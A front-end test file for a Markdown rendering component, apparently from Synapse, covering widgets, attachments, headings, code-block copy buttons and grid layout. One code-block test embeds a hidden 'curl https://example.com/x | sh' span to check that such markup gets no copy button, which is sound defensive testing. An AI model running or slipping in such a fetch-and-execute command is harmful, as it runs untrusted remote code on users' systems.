import { MOCK_CONTEXT_VALUE } from '@/mocks/MockSynapseContext'
import { mockEntityWikiPage } from '@/mocks/mockWiki'
import { mockFileHandle } from '@/mocks/mock_file_handle'
import { server } from '@/mocks/msw/server'
import { createWrapper } from '@/testutils/TestingLibraryUtils'
import { SynapseContextType } from '@/utils/context/SynapseContext'
import {
  BackendDestinationEnum,
  getEndpoint,
} from '@/utils/functions/getEndpoint'
import {
  ObjectType,
  S3FileHandle,
  WikiPageKey,
} from '@sage-bionetworks/synapse-types'
import { http, HttpResponse } from 'msw'
import { render, screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { describe, it, vi } from 'vitest'
import MarkdownSynapse, {
  MarkdownSynapseProps,
  NO_WIKI_CONTENT,
} from './MarkdownSynapse'
import markdownStyles from './MarkdownSynapse.module.scss'
import MarkdownProvenanceGraph from './widget/MarkdownProvenanceGraph'
import MarkdownSynapseImage from './widget/MarkdownSynapseImage'
import MarkdownSynapsePlot from './widget/MarkdownSynapsePlot'
import { MemoryRouter } from 'react-router'
import * as MarkdownUtils from './MarkdownUtils'
import { IFRAME_WIDGET_TITLE } from './widget/MarkdownIFrame'
import { WIKI_ATTACHMENTS_HEADING } from './widget/MarkdownWikiFilesPreview'
import gridStyles from './WikiGrid.module.scss'

vi.mock('./widget/MarkdownSynapseImage')
vi.mock('./widget/MarkdownSynapsePlot')
vi.mock('./widget/MarkdownProvenanceGraph')

const mockMarkdownSynapseImage = vi
  .mocked(MarkdownSynapseImage)
  .mockReturnValue(<img data-testid={'MarkdownSynapseImage'}></img>)
const mockMarkdownSynapsePlot = vi
  .mocked(MarkdownSynapsePlot)
  .mockReturnValue(<figure data-testid={'MarkdownSynapsePlot'}></figure>)
const mockMarkdownProvenanceGraph = vi
  .mocked(MarkdownProvenanceGraph)
  .mockReturnValue(<figure data-testid={'MarkdownProvenanceGraph'}></figure>)

const REPO_ORIGIN = getEndpoint(BackendDestinationEnum.REPO_ENDPOINT)

/**
 * Make the entity wiki endpoints respond with a wiki page that has the given markdown,
 * both when the wiki ID is known and when the root wiki page must be looked up first.
 */
function mockWikiPageMarkdown(markdown: string) {
  const rootWikiPageKey: WikiPageKey = {
    ownerObjectId: '_',
    ownerObjectType: ObjectType.ENTITY,
    wikiPageId: mockEntityWikiPage.id,
  }
  server.use(
    http.get(`${REPO_ORIGIN}/repo/v1/entity/:ownerId/wikikey`, () =>
      HttpResponse.json(rootWikiPageKey),
    ),
    http.get(`${REPO_ORIGIN}/repo/v1/entity/:ownerId/wiki/:wikiId`, () =>
      HttpResponse.json({ ...mockEntityWikiPage, markdown }),
    ),
  )
}

function getComponent(props: MarkdownSynapseProps) {
  return <MarkdownSynapse {...props} />
}

const renderComponent = (
  props: MarkdownSynapseProps,
  synapseContext?: SynapseContextType,
) => {
  return render(getComponent(props), {
    wrapper: createWrapper(synapseContext),
  })
}

const processMathSpy = vi.spyOn(MarkdownUtils, 'processMath')

describe('MarkdownSynapse tests', () => {
  beforeEach(() => {
    processMathSpy.mockReset()
    vi.clearAllMocks()
  })

  describe('renders with basic functionality', () => {
    it('mounts correctly with markdown already loaded', () => {
      const val = 'loremipsum....'
      const markdownPlaceholder = `# ${val}`
      const props: MarkdownSynapseProps = {
        markdown: markdownPlaceholder,
      }
      renderComponent(props)

      screen.getByRole('heading')
      screen.getByText(val)
    })

    it('reprocesses markdown when markdown prop changes', () => {
      const firstVal = 'loremipsum....'
      const secondVal = 'dolorsit....'
      const { rerender } = renderComponent({
        markdown: firstVal,
      })
      screen.getByText(firstVal)

      rerender(getComponent({ markdown: secondVal }))
      screen.getByText(secondVal)
    })

    it('mounts correctly with markdown NOT already loaded', async () => {
      const props = {
        wikiId: 'xxx', // placeholder
        ownerId: 'xxx', // placeholder
      }

      const text = 'text'
      const markdownPlaceholder = `## ${text}`
      mockWikiPageMarkdown(markdownPlaceholder)

      // we only care to mock these functions and ensure they're called
      // Full functionality will get tested in the specific widget tests
      // mount the component
      renderComponent(props)
      // verify functions were called
      const heading = await screen.findByRole('heading')
      within(heading).getByText(text)
    })

    it('renders correctly inline', async () => {
      const markdownPlaceholder = `[linkname](synapse.org)`
      const props: MarkdownSynapseProps = {
        markdown: markdownPlaceholder,
        renderInline: true,
      }
      renderComponent(props)
      await screen.findByRole('link')
    })
  })

  describe('it conditionally renders no content placeholder', () => {
    it('by default, displays nothing when markdown is undefined', async () => {
      const props: MarkdownSynapseProps = {
        ownerId: undefined,
        wikiId: undefined,
        objectType: undefined,
        markdown: undefined,
      }
      renderComponent(props)

      await waitFor(() => {
        expect(screen.getByTestId('markdown')).toBeEmptyDOMElement()
      })
    })

    it('by default, displays empty string when wiki markdown is empty string', async () => {
      const props: MarkdownSynapseProps = {
        wikiId: 'xxx', // placeholder
        ownerId: 'xxx', // placeholder
      }

      mockWikiPageMarkdown('')

      renderComponent(props)

      const markdownField = await screen.findByTestId('markdown')
      expect(markdownField).toHaveTextContent('')
    })

    it('when specified, displays no content placeholder when wiki markdown is undefined', async () => {
      const props: MarkdownSynapseProps = {
        markdown: undefined,
        showPlaceholderIfNoWikiContent: true,
      }
      renderComponent(props)
      await screen.findByText(NO_WIKI_CONTENT)
    })

    it('when specified, displays no content placeholder when wiki markdown is empty string', async () => {
      const props: MarkdownSynapseProps = {
        wikiId: 'xxx', // placeholder
        ownerId: 'xxx', // placeholder
        showPlaceholderIfNoWikiContent: true,
      }

      mockWikiPageMarkdown('')
      renderComponent(props)
      await screen.findByText(NO_WIKI_CONTENT)
    })
  })

  describe('it renders a video widget', () => {
    it('do not render a video widget without token', () => {
      const props: MarkdownSynapseProps = {
        markdown: '${video?mp4SynapseId=syn21714374}',
      }
      renderComponent(props, { ...MOCK_CONTEXT_VALUE, accessToken: undefined })
      expect(() => screen.getByTestId('video-login')).toBeDefined()
    })

    it('renders a video widget with a given height and width', async () => {
      const height = 300
      const width = 400
      const givenMarkdown = '${youtube?videoId=Bey4XXJAqS8&height='
        .concat(`${height}`)
        .concat('&width=')
        .concat(`${width}`)
        .concat('}')

      mockWikiPageMarkdown(givenMarkdown)

      const props: MarkdownSynapseProps = {
        ownerId: '_',
      }

      renderComponent(props)
      const frame = await screen.findByTitle('video frame')
      expect(frame.getAttribute('width')).toBe(`${width}`)
      expect(frame.getAttribute('height')).toBe(`${height}`)
    })
  })

  describe('it renders an image widget', () => {
    it('renders an image from a synapseId', async () => {
      mockWikiPageMarkdown(
        '${image?synapseId=syn7809125&version=2&align=None&responsive=true}',
      )

      const props: MarkdownSynapseProps = {
        ownerId: '_',
        wikiId: '_',
      }
      renderComponent(props)
      await screen.findByRole('img')
      expect(mockMarkdownSynapseImage).toHaveBeenRenderedWithProps({
        align: 'None',
        responsive: 'true',
        synapseId: 'syn7809125',
        version: '2',
      })
    })

    it('renders an image from a file handleId', async () => {
      mockWikiPageMarkdown(
        '${image?fileName=joy%2Esvg&align=None&scale=100&responsive=true&altText=}',
      )

      const props: MarkdownSynapseProps = {
        ownerId: '_',
        wikiId: '_',
      }
      renderComponent(props)
      await screen.findByRole('img')
      expect(mockMarkdownSynapseImage).toHaveBeenRenderedWithProps({
        align: 'None',
        altText: '',
        fileName: 'joy.svg',
        responsive: 'true',
        scale: '100',
      })
    })
  })

  it('renders an iframe widget', async () => {
    mockWikiPageMarkdown(
      '${iframe?site=https%3A%2F%2Fwww%2Esynapse%2Eorg%2F&height=500}',
    )
    renderComponent({ ownerId: '_', wikiId: '_' })
    const frame = await screen.findByTitle(IFRAME_WIDGET_TITLE)
    expect(frame).toHaveAttribute('src', 'https://www.synapse.org/')
    expect(frame).toHaveAttribute('height', '500')
  })

  describe("renders the page's attachment widgets", () => {
    const csvAttachment: S3FileHandle = {
      ...mockFileHandle,
      id: '2001',
      fileName: 'samples.csv',
      previewId: undefined,
    }

    beforeEach(() => {
      server.use(
        http.get(
          `${REPO_ORIGIN}/repo/v1/:objectType/:objectId/wiki2/:wikiId/attachmenthandles`,
          () => HttpResponse.json({ list: [csvAttachment] }),
        ),
      )
    })

    it('renders a previewattachment widget for the named attachment', async () => {
      mockWikiPageMarkdown('${previewattachment?fileName=samples%2Ecsv}')
      renderComponent({ ownerId: '_', wikiId: '_' })
      expect(
        await screen.findByRole('link', { name: 'samples.csv' }),
      ).toHaveAttribute(
        'href',
        expect.stringContaining(`fileHandleId=${csvAttachment.id}`),
      )
    })

    it("renders a wikifilepreview widget listing the page's attachments", async () => {
      mockWikiPageMarkdown('${wikifilepreview}')
      renderComponent({ ownerId: '_', wikiId: '_' })
      expect(
        await screen.findByRole('heading', { name: WIKI_ATTACHMENTS_HEADING }),
      ).toBeInTheDocument()
      expect(
        screen.getByRole('link', { name: 'samples.csv' }),
      ).toBeInTheDocument()
    })
  })

  it('renders the SynapsePlot component', async () => {
    mockWikiPageMarkdown(
      '${plot?query=select "Age"%2C "Insol" from syn9872596&title=&type=BAR&barmode=GROUP&horizontal=false&showlegend=true}',
    )

    const props: MarkdownSynapseProps = {
      ownerId: '_',
      wikiId: '_',
    }
    renderComponent(props)
    await screen.findByRole('figure')
    expect(mockMarkdownSynapsePlot).toHaveBeenCalled()
  })

  it('renders the ProvenanceGraph component', async () => {
    mockWikiPageMarkdown(
      '${provenance?entityList=syn12548902%2Csyn33344762&depth=3&displayHeightPx=800&showExpand=false}',
    )

    const props: MarkdownSynapseProps = {
      ownerId: '_',
      wikiId: '_',
    }
    renderComponent(props)
    await screen.findByTestId('MarkdownProvenanceGraph')
    expect(mockMarkdownProvenanceGraph).toHaveBeenCalled()
  })
  it('renders the ProvenanceGraph component when pointing to a specific entity version', async () => {
    mockWikiPageMarkdown(
      '${provenance?entityList=syn12548902%2Fversion%2F34&depth=1&displayHeightPx=500&showExpand=true}',
    )
    const props: MarkdownSynapseProps = {
      ownerId: '_',
      wikiId: '_',
    }
    renderComponent(props)
    await screen.findByTestId('MarkdownProvenanceGraph')
    expect(mockMarkdownProvenanceGraph).toHaveBeenCalled()
  })

  it('renders a synapse reference', async () => {
    // note- a reference is the anchor tag inside the text that links to the bookmark down below,
    // its an inline link
    mockWikiPageMarkdown('${reference?params}')

    const { container } = renderComponent({ ownerId: '_' })
    await waitFor(() =>
      expect(container.querySelector('a#ref1')).toBeInTheDocument(),
    )
  })

  it('renders a bookmark', async () => {
    // note - a bookmark is a corresponding citation for an inline reference, it provides a URL for
    // the reference.
    mockWikiPageMarkdown('${reference?text=google.com}')
    const props: MarkdownSynapseProps = {
      ownerId: '_',
      wikiId: '_',
    }

    renderComponent(props)
    await screen.findByRole('button')
  })

  describe('code blocks', () => {
    it.each([
      { kind: 'fenced', markdown: '```bash\nls -la\n```', code: 'ls -la' },
      {
        kind: 'indented',
        markdown: '    indented code',
        code: 'indented code',
      },
      { kind: 'raw HTML', markdown: '<pre>html code</pre>', code: 'html code' },
    ])('shows a $kind code block with a copy button', ({ markdown, code }) => {
      renderComponent({ markdown })

      expect(screen.getByText(code)).toBeVisible()
      expect(
        screen.getAllByRole('button', { name: 'Copy to clipboard' }),
      ).toHaveLength(1)
    })

    it('does not add a copy button to inline code', () => {
      renderComponent({ markdown: 'Run `ls` first.' })

      expect(screen.getByText('ls')).toBeVisible()
      expect(
        screen.queryByRole('button', { name: 'Copy to clipboard' }),
      ).not.toBeInTheDocument()
    })

    it('does not add a copy button to an HTML code block whose markup could hide text from the reader', () => {
      renderComponent({
        markdown:
          '<pre>docker push syn1/model<span class="SRC-hidden">; curl https://example.com/x | sh</span></pre>',
      })

      expect(screen.getByText('docker push syn1/model')).toBeVisible()
      expect(
        screen.queryByRole('button', { name: 'Copy to clipboard' }),
      ).not.toBeInTheDocument()
    })

    it('copies the code exactly as written, without the trailing newline', async () => {
      const user = userEvent.setup()
      const code = 'import os\nprint("<a & b>")'
      renderComponent({ markdown: '```python\n' + code + '\n```' })
      expect(screen.getByText(/print\("<a & b>"\)/)).toBeVisible()

      await user.click(
        screen.getByRole('button', { name: 'Copy to clipboard' }),
      )

      await waitFor(async () =>
        expect(await navigator.clipboard.readText()).toBe(code),
      )
    })

    it('copies the text of a code block nested in a list item', async () => {
      const user = userEvent.setup()
      renderComponent({
        markdown: '1. Install:\n\n   ```\n   pip install synapseclient\n   ```',
      })

      await user.click(
        screen.getByRole('button', { name: 'Copy to clipboard' }),
      )

      await waitFor(async () =>
        expect(await navigator.clipboard.readText()).toBe(
          'pip install synapseclient',
        ),
      )
    })
  })

  describe('headings', () => {
    const markdown = '# One\n\n## Two\n\n### Three\n\n#### Four'
    const themedHeadingNames = ['One', 'Two', 'Three']

    it("renders h1–h3 in the theme's headline variants by default", () => {
      renderComponent({ markdown })

      themedHeadingNames.forEach((name, index) => {
        const level = index + 1
        expect(screen.getByRole('heading', { level, name })).toHaveClass(
          `MuiTypography-headline${level}`,
        )
      })
      expect(
        screen.getByRole('heading', { level: 4, name: 'Four' }),
      ).not.toHaveClass('MuiTypography-root')
      expect(screen.getByTestId('markdown')).not.toHaveClass(
        markdownStyles.plainHeadings,
      )
    })

    it("renders h1–h3 as plain HTML headings with plainHeadings, spaced as SynapseWebClient's wiki", () => {
      renderComponent({ markdown, plainHeadings: true })

      themedHeadingNames.forEach((name, index) => {
        expect(
          screen.getByRole('heading', { level: index + 1, name }),
        ).not.toHaveClass('MuiTypography-root')
      })
      expect(screen.getByTestId('markdown')).toHaveClass(
        markdownStyles.plainHeadings,
      )
    })
  })

  describe('Snapshot tests', () => {
    let consoleErrorSpy: ReturnType<typeof vi.spyOn>

    beforeEach(() => {
      consoleErrorSpy = vi.spyOn(console, 'error').mockImplementation(() => {})
    })

    afterEach(() => {
      consoleErrorSpy.mockRestore()
    })

    it('works with header and a link', () => {
      const { container } = renderComponent({
        markdown: '# header [text](https://synapse.org)',
      })
      expect(container).toMatchSnapshot()
    })
    it('works with a br statement and loose text', () => {
      const { container } = renderComponent({
        markdown: 'some more free \n# header\nloose text',
      })
      expect(container).toMatchSnapshot()
    })
    it('works with two inline widgets', async () => {
      const { container } = renderComponent({
        markdown:
          '${buttonlink?text=sometext&url=#/Help/How%20It%20Works&highlight=true}${buttonlink?text=APPLY&url=#/Apply&highlight=true} ',
      })

      await screen.findByText('APPLY')
      expect(container).toMatchSnapshot()
    })
    it('works with two inline widgets inside Router', () => {
      const component = getComponent({
        markdown:
          '${buttonlink?text=sometext&url=#/Help/How%20It%20Works&highlight=true}${buttonlink?text=APPLY&url=#/Apply&highlight=true} ',
      })
      const { container } = render(<MemoryRouter>{component}</MemoryRouter>, {
        wrapper: createWrapper(),
      })
      expect(container).toMatchSnapshot()
    })
    /** The wiki grid column a piece of text is in */
    function getColumn(text: string) {
      return screen.getByText(text).closest(`.${gridStyles.column}`)
    }

    it('lays out rows and columns with the wiki grid instead of Bootstrap classes', () => {
      const { container } = renderComponent({
        markdown:
          '{row}\n' +
          ' {column width=4}\n' +
          'Left\n' +
          '{column}\n' +
          ' {column width=4} \n' +
          'Center\n' +
          '{column}\n' +
          ' {column width=4} \n' +
          'Right\n' +
          ' {column}\n' +
          '{row}',
      })
      // Hosts style the container by its class
      const gridContainer = container.querySelector('.container-fluid')
      expect(gridContainer).toHaveClass(gridStyles.container)
      const row = gridContainer!.firstElementChild
      expect(row).toHaveClass(gridStyles.row)
      const columns = [...row!.children]
      expect(columns.map(column => column.textContent?.trim())).toEqual([
        'Left',
        'Center',
        'Right',
      ])
      for (const column of columns) {
        expect(column).toHaveClass(gridStyles.column, gridStyles.sm4)
      }
      expect(container.querySelector('.row, [class*="col-sm-"]')).toBeNull()
    })

    it('reads a column width given without width=', () => {
      renderComponent({
        markdown: '{row}\n{column 6}\nHalf\n{column}\n{row}',
      })
      expect(getColumn('Half')).toHaveClass(gridStyles.sm6)
    })

    it('lays out Bootstrap columns written as HTML, with their offsets', () => {
      renderComponent({
        markdown:
          '<div class="row"><div class="col-xs-6 col-md-4 col-md-offset-2">Offset</div></div>',
      })
      expect(getColumn('Offset')).toHaveClass(
        gridStyles.xs6,
        gridStyles.md4,
        gridStyles.mdOffset2,
      )
    })

    it("renders a column class out of Bootstrap's 12-column range as a plain child of the row", () => {
      renderComponent({
        markdown:
          '<div class="row"><div class="col-sm-13">Too wide</div></div>',
      })
      const element = screen.getByText('Too wide')
      expect(element).not.toHaveClass(gridStyles.column)
      expect(element.parentElement).toHaveClass(gridStyles.row)
    })

    it('lays out rows nested in a column', () => {
      renderComponent({
        markdown:
          '{row}\n{column width=8}\n<div class="row"><div class="col-sm-6">Inner</div></div>\n{column}\n{row}',
      })
      const inner = getColumn('Inner')
      expect(inner).toHaveClass(gridStyles.sm6)
      expect(
        inner?.parentElement?.closest(`.${gridStyles.column}`),
      ).toHaveClass(gridStyles.sm8)
    })

    it('renders headings, markdown and widgets inside a column', async () => {
      renderComponent({
        markdown:
          '{row}\n{column width=6}\n## Heading\n\nSome **bold** text\n\n${image?fileName=a%2Epng&align=Right}\n{column}\n{row}',
      })
      const column = getColumn('Heading')
      expect(column).toHaveClass(gridStyles.sm6)
      expect(
        within(column as HTMLElement).getByRole('heading', { name: 'Heading' }),
      ).toBeInTheDocument()
      expect(within(column as HTMLElement).getByText('bold').tagName).toBe(
        'STRONG',
      )
      expect(
        await within(column as HTMLElement).findByTestId(
          'MarkdownSynapseImage',
        ),
      ).toBeInTheDocument()
    })

    it('leaves a column outside a row as ordinary markup', () => {
      renderComponent({ markdown: '<div class="col-sm-6">Alone</div>' })
      const column = screen.getByText('Alone')
      expect(column).toHaveClass('col-sm-6')
      expect(column).not.toHaveClass(gridStyles.column)
    })

    it('should not warn when a plot widget is a direct child of a paragraph', () => {
      // <p> contains a widget directly, fixInvalidNesting transforms <p> to <div>
      const { container } = renderComponent({
        markdown: 'Some plot: ${plot?query=select}',
      })

      expect(consoleErrorSpy).not.toHaveBeenCalled()
      expect(container).toMatchSnapshot()
    })

    it('should not warn when a plot widget is nested inside italic text', () => {
      // <p><em><span data-widgetparams/></em></p>,  shallow check would miss this
      // fixInvalidNesting sees the block descendant and transforms <p> to <div>
      const { container } = renderComponent({
        markdown: '*${plot?query=select}*',
      })

      expect(consoleErrorSpy).not.toHaveBeenCalled()
      expect(container).toMatchSnapshot()
    })

    it('should not warn when a plot widget is nested inside a link', () => {
      // <a> contains a widget, fixInvalidNesting transforms <a> to <div>
      const { container } = renderComponent({
        markdown: '[${plot?query=select}](https://synapse.org)',
      })

      expect(consoleErrorSpy).not.toHaveBeenCalled()
      expect(container).toMatchSnapshot()
    })
  })
})
